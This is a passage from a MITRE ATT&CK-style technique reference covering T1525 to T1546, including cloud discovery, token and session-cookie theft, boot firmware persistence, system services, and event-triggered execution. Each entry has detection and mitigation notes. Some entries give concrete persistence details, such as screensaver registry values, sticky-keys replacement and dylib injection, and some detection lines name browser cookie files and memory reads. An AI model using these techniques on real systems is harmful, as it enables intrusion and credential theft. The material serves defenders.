- Code Signing: Several cloud service providers support content trust models that require container images be signed by trusted sources.
- Privileged Account Management: Limit permissions associated with creating and modifying platform images or containers based on the principle of least privilege.
- Audit: Periodically check the integrity of images and containers used in cloud deployments to ensure they have not been modified to include malicious software.
Read more: https://attack.mitre.org/techniques/T1525

## T1526: Cloud Service Discovery
names: t1526; cloud service discovery
Tactic: discovery
An adversary may attempt to enumerate the cloud services running on a system after gaining access. These methods can differ from platform-as-a-service (PaaS), to infrastructure-as-a-service (IaaS), or software-as-a-service (SaaS). Many services exist throughout the various cloud providers and can include Continuous Integration and Continuous Delivery (CI/CD), Lambda Functions, Entra ID, etc. They may also include security services, such as AWS GuardDuty and Microsoft Defender for Cloud, and logging services, such as AWS CloudTrail and Google Cloud Audit Logs.
Detect: Unusual enumeration of services and resources through cloud APIs such as AWS CLI describe-*, Azure Resource Manager queries, or GCP project listings.
Read more: https://attack.mitre.org/techniques/T1526

## T1528: Steal Application Access Token
names: t1528; steal application access token
Tactic: credential access
Adversaries can steal application access tokens as a means of acquiring credentials to access remote systems and resources.
Application access tokens are used to make authorized API requests on behalf of a user or service and are commonly used as a way to access resources in cloud and container-based applications and software-as-a-service (SaaS). Adversaries who steal account API tokens in cloud and containerized environments may be able to access data and perform actions with the permissions of these accounts, which can lead to privilege escalation and further compromise of the environment.
For example, in Kubernetes environments, processes running inside a container may communicate with the Kubernetes API server using service account tokens. If a container is compromised, an adversary may be able to steal the container’s token and thereby gain access to Kubernetes API commands.
Detect: Access and retrieval of container service account tokens followed by unauthorized API requests using those tokens to interact with the Kubernetes API server or internal services.
Prevent:
- Restrict Web-Based Content: Administrators can block end-user consent to OAuth applications, disabling users from authorizing third-party apps through OAuth 2.0 and forcing administrative consent for all requests.
- Audit: Administrators should audit all cloud and container accounts to ensure that they are necessary and that the permissions granted to them are appropriate.
- User Training: Users need to be trained to not authorize third-party applications they don’t recognize.
- User Account Management: Enforce role-based access control to limit accounts to the least privileges they require.
Read more: https://attack.mitre.org/techniques/T1528

## T1529: System Shutdown/Reboot
names: t1529; system shutdown/reboot
Tactic: impact
Adversaries may shut down/reboot systems to interrupt access to, or aid in the destruction of, those systems. Operating systems may contain commands to initiate a shutdown/reboot of a machine or network device. In some cases, these commands may also be used to initiate a shutdown/reboot of a remote computer or network device via Network Device CLI (e.g. reload). They may also include shutdown/reboot of a virtual machine via hypervisor / cloud consoles or command line tools.
Shutting down or rebooting systems may disrupt access to computer resources for legitimate users while also impeding incident response/recovery.
Detect: Detect 'shutdown', 'reboot', or 'systemctl poweroff' executions with auditd/syslog and absence of scheduled maintenance windows or approved user context.
Read more: https://attack.mitre.org/techniques/T1529

## T1530: Data from Cloud Storage
names: t1530; data from cloud storage
Tactic: collection
Adversaries may access data from cloud storage.
Many IaaS providers offer solutions for online data object storage such as Amazon S3, Azure Storage, and Google Cloud Storage. Similarly, SaaS enterprise platforms such as Office 365 and Google Workspace provide cloud-based document storage to users through services such as OneDrive and Google Drive, while SaaS application providers such as Slack, Confluence, Salesforce, and Dropbox may provide cloud storage solutions as a peripheral or primary use case of their platform.
Detect: Spike in object access from new IAM user or role followed by data exfiltration to external IPs
Prevent:
- User Account Management: Configure user permissions groups and roles for access to cloud storage.
- Encrypt Sensitive Information: Encrypt data stored at rest in cloud storage.
- Restrict File and Directory Permissions: Use access control lists on storage systems and objects.
- Filter Network Traffic: Cloud service providers support IP-based restrictions when accessing cloud resources.
Read more: https://attack.mitre.org/techniques/T1530

## T1531: Account Access Removal
names: t1531; account access removal
Tactic: impact
Adversaries may interrupt availability of system and network resources by inhibiting access to accounts utilized by legitimate users. Accounts may be deleted, locked, or manipulated (ex: changed credentials, revoked permissions for SaaS platforms such as Sharepoint) to remove access to accounts. Adversaries may also subsequently log off and/or perform a System Shutdown/Reboot to set malicious changes into place.
In Windows, Net utility, Set-LocalUser and Set-ADAccountPassword PowerShell cmdlets may be used by adversaries to modify user accounts. Accounts could also be disabled by Group Policy. In Linux, the passwd utility may be used to change passwords. On ESXi servers, accounts can be removed or modified via esxcli (system account set, system account remove).
Detect: Password changes or account deletions via 'passwd', 'userdel', or 'chage' preceded by interactive shell or remote command execution from non-privileged accounts.
Read more: https://attack.mitre.org/techniques/T1531

## T1534: Internal Spearphishing
names: t1534; internal spearphishing
Tactic: lateral movement
After they already have access to accounts or systems within the environment, adversaries may use internal spearphishing to gain access to additional information or compromise other users within the same organization. Internal spearphishing is multi-staged campaign where a legitimate account is initially compromised either by controlling the user's device or by compromising the account credentials of the user. Adversaries may then attempt to take advantage of the trusted internal account to increase the likelihood of tricking more victims into falling for phish attempts, often incorporating Impersonation.
For example, adversaries may leverage Spearphishing Attachment or Spearphishing Link as part of internal spearphishing to deliver a payload or redirect to an external site to capture credentials through Input Capture on sites that mimic login interfaces.
Detect: Delivery of suspicious internal communication (e.g., Thunderbird, Evolution) using compromised internal accounts.
Read more: https://attack.mitre.org/techniques/T1534

## T1535: Unused/Unsupported Cloud Regions
names: t1535; unused/unsupported cloud regions
Tactic: stealth
Adversaries may create cloud instances in unused geographic service regions in order to evade detection. Access is usually obtained through compromising accounts used to manage cloud infrastructure.
Cloud service providers often provide infrastructure throughout the world in order to improve performance, provide redundancy, and allow customers to meet compliance requirements. Oftentimes, a customer will only use a subset of the available regions and may not actively monitor other regions. If an adversary creates resources in an unused region, they may be able to operate undetected.
A variation on this behavior takes advantage of differences in functionality across cloud regions. An adversary could utilize regions which do not support advanced detection services in order to avoid detection of their activity.
Detect: Detects creation of cloud instances, services, or resources in normally unused or unsupported regions, especially following initial account access or credential use from known regions.
Prevent:
- Software Configuration: Cloud service providers may allow customers to deactivate unused regions.
Read more: https://attack.mitre.org/techniques/T1535

## T1537: Transfer Data to Cloud Account
names: t1537; transfer data to cloud account
Tactic: exfiltration
Adversaries may exfiltrate data by transferring the data, including through sharing/syncing and creating backups of cloud environments, to another cloud account they control on the same service.
A defender who is monitoring for large transfers to outside the cloud environment through normal file transfers or over command and control channels may not be watching for data transfers to another account within the same cloud provider. Such transfers may utilize existing cloud provider APIs and the internal address space of the cloud provider to blend into normal traffic or avoid data transfers over external network interfaces.
Adversaries may also use cloud-native mechanisms to share victim data with adversary-controlled cloud accounts, such as creating anonymous file sharing links or, in Azure, a shared access signature (SAS) URI.
Detect: Detects snapshot sharing, backup exports, or data object transfers from victim-owned cloud accounts to other cloud identities within the same provider (e.g., AWS, Azure) using snapshot sharing, S3 bucket policy updates, or SAS URI generation.
Prevent:
- Data Loss Prevention: Data loss prevention can prevent and block sensitive data from being shared with individuals outside an organization.
- User Account Management: Limit user account and IAM policies to the least privileges required.
- Software Configuration: Configure appropriate data sharing restrictions in cloud services.
- Filter Network Traffic: Implement network-based filtering restrictions to prohibit data transfers to untrusted VPCs.
Read more: https://attack.mitre.org/techniques/T1537

## T1538: Cloud Service Dashboard
names: t1538; cloud service dashboard
Tactic: discovery
An adversary may use a cloud service dashboard GUI with stolen credentials to gain useful information from an operational cloud environment, such as specific services, resources, and features. For example, the GCP Command Center can be used to view all assets, review findings of potential security risks, and run additional queries, such as finding public IP addresses and open ports.
Depending on the configuration of the environment, an adversary may be able to enumerate more information via the graphical dashboard than an API. This also allows the adversary to gain information without manually making any API requests.
Detect: Detects web console login events followed by read-only or metadata retrieval activity from GUI sources (e.g., browser session, mobile client) rather than API/CLI sources.
Prevent:
- User Account Management: Enforce the principle of least-privilege by limiting dashboard visibility to only the resources required.
Read more: https://attack.mitre.org/techniques/T1538

## T1539: Steal Web Session Cookie
names: t1539; steal web session cookie
Tactic: credential access
An adversary may steal web application or service session cookies and use them to gain access to web applications or Internet services as an authenticated user without needing credentials. Web applications and services often use session cookies as an authentication token after a user has authenticated to a website.
Cookies are often valid for an extended period of time, even if the web application is not actively used. Cookies can be found on disk, in the process memory of the browser, and in network traffic to remote systems. Additionally, other applications on the targets machine might store sensitive authentication cookies in memory (e.g. apps which authenticate to cloud services). Session cookies can be used to bypasses some multi-factor authentication protocols.
Detect: Detects access to known browser cookie files (e.g., ~/.mozilla/firefox/*.default/cookies.sqlite, ~/.config/google-chrome/) and suspicious reads of browser memory via /proc/pid/mem or ptrace.
Prevent:
- Audit: Implement auditing for authentication activities and user logins to detect the use of stolen session cookies.
- Software Configuration: Configure browsers or tasks to regularly delete persistent cookies.
- Restrict Web-Based Content: Restrict or block web-based content that could be used to extract session cookies or credentials stored in browsers.
- Multi-factor Authentication: Deploy hardware-based token (e.g., YubiKey or FIDO key), which incorporates the target login domain as part of the negotiation protocol, will prevent session cookie theft through proxy methods.
Read more: https://attack.mitre.org/techniques/T1539

## T1542: Pre-OS Boot
names: t1542; pre-os boot
Tactic: stealth, persistence
Adversaries may abuse Pre-OS Boot mechanisms as a way to establish persistence on a system. During the booting process of a computer, firmware and various startup services are loaded before the operating system. These programs control flow of execution before the operating system takes control.
Adversaries may overwrite data in boot drivers or firmware such as BIOS (Basic Input/Output System) and The Unified Extensible Firmware Interface (UEFI) to persist on systems at a layer below the operating system. This can be particularly difficult to detect as malware at this level will not be detected by host software-based defenses.
Detect: Detection of writes to /boot or EFI directories outside of expected package manager updates.
Prevent:
- Limit Access to Resource Over Network: Prevent access to file shares, remote access to systems, unnecessary services.
- Audit: Perform audits or scans of systems, permissions, insecure software, insecure configurations, etc. to identify potential weaknesses.
- Update Software: Patch the BIOS and EFI as necessary.
- Privileged Account Management: Ensure proper permissions are in place to help prevent adversary access to privileged accounts necessary to perform these actions
Read more: https://attack.mitre.org/techniques/T1542

## T1542.001: Pre-OS Boot: System Firmware
names: t1542.001; system firmware
Tactic: stealth, persistence
Adversaries may modify system firmware to persist on systems.The BIOS (Basic Input/Output System) and The Unified Extensible Firmware Interface (UEFI) or Extensible Firmware Interface (EFI) are examples of system firmware that operate as the software interface between the operating system and hardware of a computer.
System firmware like BIOS and (U)EFI underly the functionality of a computer and may be modified by an adversary to perform or assist in malicious activity. Capabilities exist to overwrite the system firmware, which may give sophisticated adversaries a means to install malicious firmware updates as a means of persistence on a system that may be difficult to detect.
Detect: Unexpected write operations to BIOS/UEFI firmware regions or EFI boot partitions that do not correlate with legitimate vendor firmware updates.
Prevent:
- Boot Integrity: Check the integrity of the existing BIOS or EFI to determine if it is vulnerable to modification.
- Update Software: Patch the BIOS and EFI as necessary.
- Privileged Account Management: Prevent adversary access to privileged accounts or access necessary to perform this technique.
Read more: https://attack.mitre.org/techniques/T1542/001

## T1542.002: Pre-OS Boot: Component Firmware
names: t1542.002; component firmware
Tactic: stealth, persistence
Adversaries may modify component firmware to persist on systems. Some adversaries may employ sophisticated means to compromise computer components and install malicious firmware that will execute adversary code outside of the operating system and main system firmware or BIOS. This technique may be similar to System Firmware but conducted upon other system components/devices that may not have the same capability or level of integrity checking.
Malicious component firmware could provide both a persistent level of access to systems despite potential typical failures to maintain access and hard disk re-images, as well as a way to evade host software-based defenses and integrity checks.
Detect: Detection of suspicious use of ioctl/sysfs calls to access device firmware, unexpected flashing tools execution, and anomalous firmware checksums logged by SMART or kernel audit mechanisms.
Prevent:
- Update Software: Perform regular firmware updates to mitigate risks of exploitation and/or abuse.
Read more: https://attack.mitre.org/techniques/T1542/002

## T1542.003: Pre-OS Boot: Bootkit
names: t1542.003; bootkit
Tactic: stealth, persistence
Adversaries may use bootkits to persist on systems. A bootkit is a malware variant that modifies the boot sectors of a hard drive, allowing malicious code to execute before a computer's operating system has loaded. Bootkits reside at a layer below the operating system and may make it difficult to perform full remediation unless an organization suspects one was used and can act accordingly.
In BIOS systems, a bootkit may modify the Master Boot Record (MBR) and/or Volume Boot Record (VBR). The MBR is the section of disk that is first loaded after completing hardware initialization by the BIOS. It is the location of the boot loader. An adversary who has raw access to the boot drive may overwrite this area, diverting execution during startup from the normal boot loader to adversary code.
Detect: Detection of suspicious write operations to block devices, modifications of bootloader files (GRUB, initrd, vmlinuz), and unexpected changes within the EFI System Partition.
Prevent:
- Boot Integrity: Use Trusted Platform Module technology and a secure or trusted boot process to prevent system integrity from being compromised.
- Privileged Account Management: Ensure proper permissions are in place to help prevent adversary access to privileged accounts necessary to install a bootkit.
Read more: https://attack.mitre.org/techniques/T1542/003

## T1542.004: Pre-OS Boot: ROMMONkit
names: t1542.004
Tactic: stealth, persistence
Adversaries may abuse the ROM Monitor (ROMMON) by loading an unauthorized firmware with adversary code to provide persistent access and manipulate device behavior that is difficult to detect.
ROMMON is a Cisco network device firmware that functions as a boot loader, boot image, or boot helper to initialize hardware and software when the platform is powered on or reset. Similar to TFTP Boot, an adversary may upgrade the ROMMON image locally or remotely (for example, through TFTP) with adversary code and restart the device in order to overwrite the existing ROMMON image. This provides adversaries with the means to update the ROMMON to gain persistence on a system in a way that may be difficult to detect.
Detect: Detection of anomalous ROMMON image changes or upgrades, unexpected reboots following firmware updates, and unauthorized use of firmware upgrade commands or TFTP transfers.
Prevent:
- Boot Integrity: Enable secure boot features to validate the digital signature of the boot environment and system image using a special purpose hardware device.
- Audit: Periodically check the integrity of system image to ensure it has not been modified.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific protocols, such as TFTP, can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1542/004

## T1542.005: Pre-OS Boot: TFTP Boot
names: t1542.005; tftp boot
Tactic: stealth, persistence
Adversaries may abuse netbooting to load an unauthorized network device operating system from a Trivial File Transfer Protocol (TFTP) server. TFTP boot (netbooting) is commonly used by network administrators to load configuration-controlled network device images from a centralized management server. Netbooting is one option in the boot sequence and can be used to centralize, manage, and control device images.
Detect: Detection of unauthorized changes to boot configurations pointing to TFTP servers, unusual firmware loads during netbooting, or suspicious TFTP traffic.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific protocols, such as TFTP, can be used to mitigate activity at the network level.
- Operating System Configuration: Follow vendor device hardening best practices to disable unnecessary and unused features and services, avoid using default configurations and passwords, and introduce logging and auditing for detection.
- Privileged Account Management: Use of Authentication, Authorization, and Accounting (AAA) systems will limit actions administrators can perform and provide a history of user actions to detect unauthorized use and abuse.
- Limit Access to Resource Over Network: Restrict use of protocols without encryption or authentication mechanisms.
Read more: https://attack.mitre.org/techniques/T1542/005

## T1543: Create or Modify System Process
names: t1543; create or modify system process
Tactic: persistence, privilege escalation
Adversaries may create or modify system-level processes to repeatedly execute malicious payloads as part of persistence. When operating systems boot up, they can start processes that perform background system functions. On Windows and Linux, these system processes are referred to as services. On macOS, launchd processes known as Launch Daemon and Launch Agent are run to finish system initialization and load user specific parameters.
Adversaries may install new services, daemons, or agents that can be configured to execute at startup or a repeatable interval in order to establish persistence. Similarly, adversaries may modify existing services, daemons, or agents to achieve the same effect.
Detect: Detects creation or modification of systemd service units, addition of cron jobs that invoke binaries on boot, or suspicious writes to /etc/init.d/.
Prevent:
- User Account Management: Limit privileges of user accounts and groups so that only authorized administrators can interact with system-level process changes and service configurations.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent an application from writing a signed vulnerable driver to the system.
- Limit Software Installation: Restrict software installation to trusted repositories only and be cautious of orphaned software packages.
- Privileged Account Management: Manage the creation, modification, use, and permissions associated to privileged accounts, including SYSTEM and root.
Read more: https://attack.mitre.org/techniques/T1543

## T1543.001: Create or Modify System Process: Launch Agent
names: t1543.001; launch agent
Tactic: persistence, privilege escalation
Adversaries may create or modify launch agents to repeatedly execute malicious payloads as part of persistence. When a user logs in, a per-user launchd process is started which loads the parameters for each launch-on-demand user agent from the property list (.plist) file found in /System/Library/LaunchAgents, /Library/LaunchAgents, and ~/Library/LaunchAgents. Property list files use the Label, ProgramArguments, and RunAtLoad keys to identify the Launch Agent's name, executable location, and execution time. Launch Agents are often installed to perform updates to programs, launch user specified programs at login, or to conduct other developer tasks.
Launch Agents can also be executed using the Launchctl command.
Detect: Detects creation or modification of user-level Launch Agents in monitored directories using .plist files with suspicious ProgramArguments or RunAtLoad keys.
Prevent:
- Restrict File and Directory Permissions: Set group policies to restrict file permissions to the ~/launchagents folder.
Read more: https://attack.mitre.org/techniques/T1543/001

## T1543.002: Create or Modify System Process: Systemd Service
names: t1543.002; systemd service
Tactic: persistence, privilege escalation
Adversaries may create or modify systemd services to repeatedly execute malicious payloads as part of persistence. Systemd is a system and service manager commonly used for managing background daemon processes (also known as services) and other system resources. Systemd is the default initialization (init) system on many Linux distributions replacing legacy init systems, including SysVinit and Upstart, while remaining backwards compatible.
Systemd utilizes unit configuration files with the .service file extension to encode information about a service's process. By default, system level unit files are stored in the /systemd/system directory of the root owned directories (/). User level unit files are stored in the /systemd/user directories of the user owned directories ($HOME).
Inside the .service unit files, the following directives are used to execute commands:
Detect: Detects the creation or modification of .service unit files in system/user-level directories, combined with execution of systemctl, service, or dynamically created drop-ins via systemd generators.
Prevent:
- User Account Management: Limit user access to system utilities such as systemctl to only users who have a legitimate need.
- Restrict File and Directory Permissions: Restrict read/write access to systemd unit files to only select privileged users who have a legitimate need to manage system services.
- Privileged Account Management: The creation and modification of systemd service unit files is generally reserved for administrators such as the Linux root user and other users with superuser privileges.
- Limit Software Installation: Restrict software installation to trusted repositories only and be cautious of orphaned software packages.
Read more: https://attack.mitre.org/techniques/T1543/002

## T1543.003: Create or Modify System Process: Windows Service
names: t1543.003; windows service
Tactic: persistence, privilege escalation
Adversaries may create or modify Windows services to repeatedly execute malicious payloads as part of persistence. When Windows boots up, it starts programs or applications called services that perform background system functions. Windows service configuration information, including the file path to the service's executable or recovery programs/commands, is stored in the Windows Registry.
Adversaries may install a new service or modify an existing service to execute at startup in order to persist on a system. Service configurations can be set or modified using system utilities (such as sc.exe), by directly modifying the Registry, or by interacting directly with the Windows API.
Detect: Detects creation or modification of Windows Services through command-line tools (e.g., sc.exe, powershell.exe), Registry key changes under HKLM\System\CurrentControlSet\Services, and service execution under SYSTEM with unsigned or anomalous binary paths.
Prevent:
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent an application from writing a signed vulnerable driver to the system.
- Operating System Configuration: Ensure that Driver Signature Enforcement is enabled to restrict unsigned drivers from being installed.
- Audit: Use auditing tools capable of detecting privilege and service abuse opportunities on systems within an enterprise and correct them.
- Code Signing: Enforce registration and execution of only legitimately signed service drivers where possible.
Read more: https://attack.mitre.org/techniques/T1543/003

## T1543.004: Create or Modify System Process: Launch Daemon
names: t1543.004; launch daemon
Tactic: persistence, privilege escalation
Adversaries may create or modify Launch Daemons to execute malicious payloads as part of persistence. Launch Daemons are plist files used to interact with Launchd, the service management framework used by macOS. Launch Daemons require elevated privileges to install, are executed for every user on a system prior to login, and run in the background without the need for user interaction. During the macOS initialization startup, the launchd process loads the parameters for launch-on-demand system-level daemons from plist files found in /System/Library/LaunchDaemons/ and /Library/LaunchDaemons/. Required Launch Daemons parameters include a Label to identify the task, Program to provide a path to the executable, and RunAtLoad to specify when the task is run. Launch Daemons are often used to provide access to shared resources, updates to software, or conduct automation tasks.
Detect: Creation or modification of .plist files in /Library/LaunchDaemons/, especially those with suspicious Program or ProgramArguments paths, combined with execution activity under launchd with elevated privileges.
Prevent:
- User Account Management: Limit privileges of user accounts and remediate Privilege Escalation vectors so only authorized administrators can create new Launch Daemons.
- Audit: Use auditing tools capable of detecting folder permissions abuse opportunities on systems, especially reviewing changes made to folders by third-party software.
Read more: https://attack.mitre.org/techniques/T1543/004

## T1543.005: Create or Modify System Process: Container Service
names: t1543.005; container service
Tactic: persistence, privilege escalation
Adversaries may create or modify container or container cluster management tools that run as daemons, agents, or services on individual hosts. These include software for creating and managing individual containers, such as Docker and Podman, as well as container cluster node-level agents such as kubelet. By modifying these services, an adversary may be able to achieve persistence or escalate their privileges on a host.
For example, by using the docker run or podman run command with the restart=always directive, a container can be configured to persistently restart on the host. A user with access to the (rootful) docker command may also be able to escalate their privileges on the host.
Detect: Correlate the creation or modification of containers using restart policies (e.g., 'always') or DaemonSets with elevated host access, service account misuse, or privileged container contexts.
Prevent:
- Software Configuration: Where possible, consider enforcing the use of container services in rootless mode to limit the possibility of privilege escalation or malicious effects on the host running the container.
- User Account Management: Limit access to utilities such as docker to only users who have a legitimate need, especially if using docker in rootful mode.
Read more: https://attack.mitre.org/techniques/T1543/005

## T1546: Event Triggered Execution
names: t1546; event triggered execution
Tactic: privilege escalation, persistence
Adversaries may establish persistence and/or elevate privileges using system mechanisms that trigger execution based on specific events. Various operating systems have means to monitor and subscribe to events such as logons or other user activity such as running specific applications/binaries. Cloud environments may also support various functions and services that monitor and can be invoked in response to specific cloud events.
Adversaries may abuse these mechanisms as a means of maintaining persistent access to a victim via repeatedly executing malicious code. After gaining access to a victim system, adversaries may create/modify event triggers to point to malicious content that will be executed whenever the event trigger is invoked.
Detect: Detects inotify or auditd configuration changes that monitor system files coupled with execution of script interpreters or binaries by cron or systemd timers.
Prevent:
- Privileged Account Management: Manage the creation, modification, use, and permissions associated to privileged accounts, including SYSTEM and root.
- Update Software: Perform regular software updates to mitigate exploitation risk.
Read more: https://attack.mitre.org/techniques/T1546

## T1546.001: Event Triggered Execution: Change Default File Association
names: t1546.001; change default file association
Tactic: privilege escalation, persistence
Adversaries may establish persistence by executing malicious content triggered by a file type association. When a file is opened, the default program used to open the file (also called the file association or handler) is checked. File association selections are stored in the Windows Registry and can be edited by users, administrators, or programs that have Registry access or by administrators using the built-in assoc utility. Applications can modify the file association for a given file extension to call an arbitrary program when a file with the given extension is opened.
Detect: Detects modification of registry keys used for default file handlers, followed by anomalous process execution from user-initiated file opens.
Read more: https://attack.mitre.org/techniques/T1546/001

## T1546.002: Event Triggered Execution: Screensaver
names: t1546.002
Tactic: privilege escalation, persistence
Adversaries may establish persistence by executing malicious content triggered by user inactivity. Screensavers are programs that execute after a configurable time of user inactivity and consist of Portable Executable (PE) files with a .scr file extension. The Windows screensaver application scrnsave.scr is located in C:\Windows\System32\, and C:\Windows\sysWOW64\ on 64-bit Windows systems, along with screensavers included with base Windows installations.
The following screensaver settings are stored in the Registry (HKCU\Control Panel\Desktop\) and could be manipulated to achieve persistence:
* SCRNSAVE.exe - set to malicious PE path
* ScreenSaveActive - set to '1' to enable the screensaver
* ScreenSaverIsSecure - set to '0' to not require a password to unlock
* ScreenSaveTimeout - sets user inactivity timeout before screensaver is executed
Detect: Unusual screensaver (.scr) executions correlated with recent registry modifications to HKCU\Control Panel\Desktop values such as SCRNSAVE.exe, ScreenSaveTimeout, and ScreenSaveActive.
Prevent:
- Execution Prevention: Block .scr files from being executed from non-standard locations.
- Disable or Remove Feature or Program: Use Group Policy to disable screensavers if they are unnecessary.
Read more: https://attack.mitre.org/techniques/T1546/002

## T1546.003: Event Triggered Execution: Windows Management Instrumentation Event Subscription
names: t1546.003; windows management instrumentation event subscription
Tactic: privilege escalation, persistence
Adversaries may establish persistence and elevate privileges by executing malicious content triggered by a Windows Management Instrumentation (WMI) event subscription. WMI can be used to install event filters, providers, consumers, and bindings that execute code when a defined event occurs. Examples of events that may be subscribed to are the wall clock time, user login, or the computer's uptime.
Adversaries may use the capabilities of WMI to subscribe to an event and execute arbitrary code when that event occurs, providing persistence on a system. Adversaries may also compile WMI scripts – using mofcomp.exe –into Windows Management Object (MOF) files (.mof extension) that can be used to create a malicious subscription.
WMI subscription execution is proxied by the WMI Provider Host process (WmiPrvSe.exe) and thus may result in elevated SYSTEM privileges.
Detect: Monitor for creation of WMI EventFilter, EventConsumer, and FilterToConsumerBinding objects through WMI or MOF file execution.
Prevent:
- User Account Management: By default, only administrators are allowed to connect remotely using WMI; restrict other users that are allowed to connect, or disallow all users from connecting remotely to WMI.
- Privileged Account Management: Prevent credential overlap across systems of administrator and privileged accounts.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent malware from abusing WMI to attain persistence.
Read more: https://attack.mitre.org/techniques/T1546/003

## T1546.004: Event Triggered Execution: Unix Shell Configuration Modification
names: t1546.004; unix shell configuration modification
Tactic: privilege escalation, persistence
Adversaries may establish persistence through executing malicious commands triggered by a user’s shell. User Unix Shells execute several configuration scripts at different points throughout the session based on events. For example, when a user opens a command-line interface or remotely logs in (such as via SSH) a login shell is initiated. The login shell executes scripts from the system (/etc) and the user’s home directory (~/) to configure the environment. All login shells on a system use /etc/profile when initiated. These configuration scripts run at the permission level of their directory and are often used to set environment variables, create aliases, and customize the user’s environment. When the shell exits or terminates, additional shell scripts are executed to ensure the shell exits appropriately.
Detect: Detects modification of shell startup/logout scripts such as ~/.bashrc, ~/.bash_profile, or /etc/profile, followed by anomalous process execution or network connections upon interactive or remote shell login.
Prevent:
- Restrict File and Directory Permissions: Making these files immutable and only changeable by certain administrators will limit the ability for adversaries to easily create user level persistence.
Read more: https://attack.mitre.org/techniques/T1546/004

## T1546.005: Event Triggered Execution: Trap
names: t1546.005
Tactic: privilege escalation, persistence
Adversaries may establish persistence by executing malicious content triggered by an interrupt signal. The trap command allows programs and shells to specify commands that will be executed upon receiving interrupt signals. A common situation is a script allowing for graceful termination and handling of common keyboard interrupts like ctrl+c and ctrl+d.
Adversaries can use this to register code to be executed when the shell encounters specific interrupts as a persistence mechanism. Trap commands are of the following format trap 'command list' signals where "command list" will be executed when "signals" are received.
Detect: Correlate file modifications in shell startup scripts (e.g., .bashrc, .profile) with embedded trap commands and observe if those changes are followed by the unexpected execution of child processes when terminal signals (e.g., SIGINT) are triggered.
Read more: https://attack.mitre.org/techniques/T1546/005

## T1546.006: Event Triggered Execution: LC_LOAD_DYLIB Addition
names: t1546.006; lc_load_dylib addition
Tactic: privilege escalation, persistence
Adversaries may establish persistence by executing malicious content triggered by the execution of tainted binaries. Mach-O binaries have a series of headers that are used to perform certain operations when a binary is loaded. The LC_LOAD_DYLIB header in a Mach-O binary tells macOS and OS X which dynamic libraries (dylibs) to load during execution time. These can be added ad-hoc to the compiled binary as long as adjustments are made to the rest of the fields and dependencies. There are tools available to perform these changes.
Adversaries may modify Mach-O binary headers to load and execute malicious dylibs every time the binary is executed. Although any changes will invalidate digital signatures on binaries because the binary is being modified, this can be remediated by simply removing the LC_CODE_SIGNATURE command from the binary so that the signature isn’t checked at load time.
Detect: Detection focuses on unauthorized modification of Mach-O binaries to include LC_LOAD_DYLIB headers pointing to malicious dylibs.
Prevent:
- Audit: Binaries can also be baselined for what dynamic libraries they require, and if an app requires a new dynamic library that wasn't included as part of an update, it should be investigated.
- Execution Prevention: Allow applications via known hashes.
- Code Signing: Enforce that all binaries be signed by the correct Apple Developer IDs.
Read more: https://attack.mitre.org/techniques/T1546/006

## T1546.007: Event Triggered Execution: Netsh Helper DLL
names: t1546.007; netsh helper dll
Tactic: privilege escalation, persistence
Adversaries may establish persistence by executing malicious content triggered by Netsh Helper DLLs. Netsh.exe (also referred to as Netshell) is a command-line scripting utility used to interact with the network configuration of a system. It contains functionality to add helper DLLs for extending functionality of the utility. The paths to registered netsh.exe helper DLLs are entered into the Windows Registry at HKLM\SOFTWARE\Microsoft\Netsh.
Adversaries can use netsh.exe helper DLLs to trigger execution of arbitrary code in a persistent manner. This execution would take place anytime netsh.exe is executed, which could happen automatically, with another persistence technique, or if other software (ex: VPN) is present on the system that executes netsh.exe as part of its normal functionality.
Detect: Detection focuses on monitoring registry modifications under HKLM\SOFTWARE\Microsoft\Netsh that indicate the addition of helper DLLs, followed by anomalous child process activity or module load behavior initiated by netsh.exe.
Read more: https://attack.mitre.org/techniques/T1546/007

## T1546.008: Event Triggered Execution: Accessibility Features
names: t1546.008; accessibility features
Tactic: privilege escalation, persistence
Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by accessibility features. Windows contains accessibility features that may be launched with a key combination before a user has logged in (ex: when the user is on the Windows logon screen). An adversary can modify the way these programs are launched to get a command prompt or backdoor without logging in to the system.
Two common accessibility programs are C:\Windows\System32\sethc.exe, launched when the shift key is pressed five times and C:\Windows\System32\utilman.exe, launched when the Windows + U key combination is pressed. The sethc.exe program is often referred to as "sticky keys", and has been used by adversaries for unauthenticated access through a remote desktop login screen.
Detect: Defenders can observe suspicious replacement or tampering of system accessibility binaries (e.g., utilman.exe, sethc.exe, osk.exe) and anomalous modifications to registry keys used to redirect accessibility programs (such as IFEO keys).
Prevent:
- Limit Access to Resource Over Network: If possible, use a Remote Desktop Gateway to manage connections and security configuration of RDP within a network.
- Operating System Configuration: To use this technique remotely, an adversary must use it in conjunction with RDP.
- Execution Prevention: Adversaries can replace accessibility features binaries with alternate binaries to execute this technique.
Read more: https://attack.mitre.org/techniques/T1546/008

## T1546.009: Event Triggered Execution: AppCert DLLs
names: t1546.009; appcert dlls
Tactic: privilege escalation, persistence
Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by AppCert DLLs loaded into processes. Dynamic-link libraries (DLLs) that are specified in the AppCertDLLs Registry key under HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager\ are loaded into every process that calls the ubiquitously used application programming interface (API) functions CreateProcess, CreateProcessAsUser, CreateProcessWithLoginW, CreateProcessWithTokenW, or WinExec.
Similar to Process Injection, this value can be abused to obtain elevated privileges by causing a malicious DLL to be loaded and run in the context of separate processes on the computer. Malicious AppCert DLLs may also provide persistence by continuously being triggered by API activity.
Detect: Detection of AppCert DLL abuse involves correlating registry modifications to the AppCertDLLs key with subsequent unexpected DLL load behavior during process creation events.
Prevent:
- Execution Prevention: Adversaries install new AppCertDLL binaries to execute this technique.
Read more: https://attack.mitre.org/techniques/T1546/009

## T1546.010: Event Triggered Execution: AppInit DLLs
names: t1546.010; appinit dlls
Tactic: privilege escalation, persistence
